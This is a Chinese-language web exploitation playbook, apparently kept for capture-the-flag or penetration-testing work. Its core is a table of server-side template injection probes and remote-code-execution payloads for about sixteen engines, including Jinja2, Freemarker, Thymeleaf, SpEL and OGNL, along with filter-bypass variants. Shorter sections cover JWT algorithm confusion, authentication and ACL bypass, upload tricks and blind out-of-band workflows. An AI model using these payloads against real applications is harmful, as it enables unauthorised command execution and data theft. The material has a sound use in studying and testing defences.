# Web Playbook —— Payload 家族与模式库

> 来源:实战复盘。教训:模板引擎 payload 不在武器库 → 现场搜 writeup。
> 本文件持续回填各家族头部 payload,开题先查表。

## 1. 模板注入(SSTI)—— 先指纹后 payload
指纹(`{{7*7}}`/`${7*7}`/`<%= 7*7 %>`/`#set($x=7*7)$x` 回显差异)
→ 引擎 → 查下表(空缺即回填目标):

| 引擎 | 探测 | RCE 头部 payload |
|---|---|---|
| Jinja2 | `{{7*7}}`→49 | `{{c.__init__.__globals__['os'].popen('id').read()}}` |
| Twig | `{{7*'7'}}`→49 | `_self.env.registerUndefinedFilterCallback("exec")` 系列 |
| Velocity | `#set($x=7*7)$x` | `#set($e="exp")$e.getClass().forName("java.lang.Runtime")` … getRuntime().exec;**注意 `#set` 后带空格的变体** |
| Freemarker | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| ERB(Ruby) | `<%= 7*7 %>` | `<%= system('id') %>` / `` <%= `id` %> `` |
| Smarty | `{7*7}` | `{system('id')}`(受 trust 限制) |
| Mako(Python) | `${7*7}`→49 | `${__import__("os").popen("id").read()}`;语句版 `<%! import os %>`;**沙箱可装,先试 `__import__`** |
| Tornado | `{{7*7}}`→49 | `{% import os %}{{ os.popen("id").read() }}` |
| Nunjucks | `{{7*7}}`→49 | `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}` |
| Pebble(Java) | `{{7*7}}`→49 | `{% set c = 1 %}{{c.getClass().forName("java.lang.Runtime").getRuntime().exec("id")}}`(3.0.9 前可;黑名单绕过用 `.TYPE`/反射变体) |
| Pug/Jade(Node) | `#{7*7}`→49 | `- var x=global.process.mainModule.require("child_process").execSync("id")` + `!{x}` 回显(**要 unescaped 插值 `!{}`**,`#{}` 会转义) |
| Thymeleaf(Java) | `[[${7*7}]]`→49 | `__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x`(fragment 预处理 `__..__` 先于转义);`*{...}` 表达式同理 |
| Handlebars | `{{this}}`回显对象;`{{7*7}}` 不算术(指纹即此) | 走 CVE 链(`#with/#split` 嵌套 constructor),payload 长且版本敏感——先查本地 CVE 表再拼 |
| Django | `{{7*7}}` 原样输出(不算术)→ 指纹 | 模板层沙箱强(underscore 属性被滤),别恋战;转向 settings 泄露 `{{settings.SECRET_KEY}}` 类配置暴露 |
| EL/SpEL(Spring) | `#{7*7}`→49 | `#{T(java.lang.Runtime).getRuntime().exec("id")}`(SpEL 不是模板引擎但常混出) |
| OGNL(Struts) | `%{7*7}`→49 | `@java.lang.Runtime@getRuntime().exec("id")`(常伴 unicode/`#` 编码绕过滤) |

指纹补充:`${7*7}` 无输出但 `#{7*7}` 有 → Thymeleaf/SpEL;`{{7*7}}` 不动但 `#{7*7}` 动 → Pug;
`{{7*7}}` 输出 `49` 且 `{{7*'7'}}` 输出 `7777777` → Jinja2(字符串重复是 Python 语义),`49` → Twig 分支再细分。

payload 家族要求:每引擎至少存"探测串 + RCE 头 + 已知变体坑"
(空格/大小写/引号转义),实测差异写注释。Java 系注意:`exec()` 吃
String[] 才带参数;回显要 `Scanner/IOUtils` 读流,或直接 OOB(dns/curl)。

## 2. 认证绕过模式
- PHP/JS 松散比较:传 JSON `true` 而非字符串命中 `==` 分支;
- 默认凭据 + 报错 oracle 探测(登录失败消息差异逐字段);
- OTP/多因子:字段缺失时的默认值、数组传参覆盖;
- JWT:alg 混淆(none/rs256→hs256)、双视图解析(头部/负载
  用不同解析器注册键)、`kid`/`jku`/`x5u` 注入、exp 类型混淆。

## 3. 路径与代理
- 反代归一化差异(编码/分号/双斜杠/大小写)绕路由 ACL;
- 裸奔内部端口直连(5000/8000/9001 类);api/options 等未鉴权
  端点泄露 secret/命令。

## 4. 反序列化/文件上传/RCE 杂项
- 上传:.htaccess/apjc、扩展名双写、Content-Type 欺骗、
  zip slip;
- Java:反序列化 gadget 头部(按版本回填);
- 已知 CVE 组件:先指纹版本再查本地 payload 表,禁止现场全网搜。

## 5. 纪律
- 每个 payload 打之前**本地 curl 复现环境差异**(Host/端口/路径);
- 回显型先验证探测串再上 RCE,盲型先搭外带回连或计时 oracle。
